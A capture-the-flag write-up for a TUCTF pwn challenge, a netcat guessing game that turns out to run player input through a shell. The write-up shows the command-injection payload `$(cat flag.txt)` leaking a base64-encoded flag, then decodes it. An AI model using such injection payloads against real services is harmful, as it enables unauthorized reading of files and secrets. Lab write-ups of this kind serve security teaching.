# Twenty-One Questions

**Category:** pwn
**Flag:** `TUCTF{Yik3s!_Y0u_F0und_m3!}`

```
nc chal.tuctf.com 30007
```

> Join me for a game of 21 Questions. Can you guess what I'm thinking of? Ask away!

You get 21 yes/no questions. The "answers" leak that the backend is running your question through something SQL-ish against the app's own source and data.

## Probing

Asking literal questions is revealing ([`game.png`](game.png)):

```
Question 1/21 > Flag                       -> "Flag" is Yes.
Question 2/21 > flag                        -> "flag" is No.
Question 3/21 > select * [from] app.py flag.txt -> Yes.
Question 4/21 > cat flag.txt                -> No.
Question 5/21 > select flag.txt             -> Yes.
...
Question 8/21 > $(cat flag.txt)             -> "VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9" is Yes.
```

Question 8 is the giveaway: the server evaluates `$(cat flag.txt)` and echoes the file's contents back as the "thing it's thinking of" — a base64 blob.

## Decode

That string is base64. CyberChef's Magic (or `base64 -d`) decodes it straight to the flag ([`decode.png`](decode.png)):

```
VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9  ->  TUCTF{Yik3s!_Y0u_F0und_m3!}
```

```flag
TUCTF{Yik3s!_Y0u_F0und_m3!}
```

## Lesson

When a guessing game "thinks of" whatever you feed it, it's evaluating your input. Treat the prompt as an injection point — here a command-substitution `$(cat flag.txt)` leaked the (base64-encoded) flag directly.
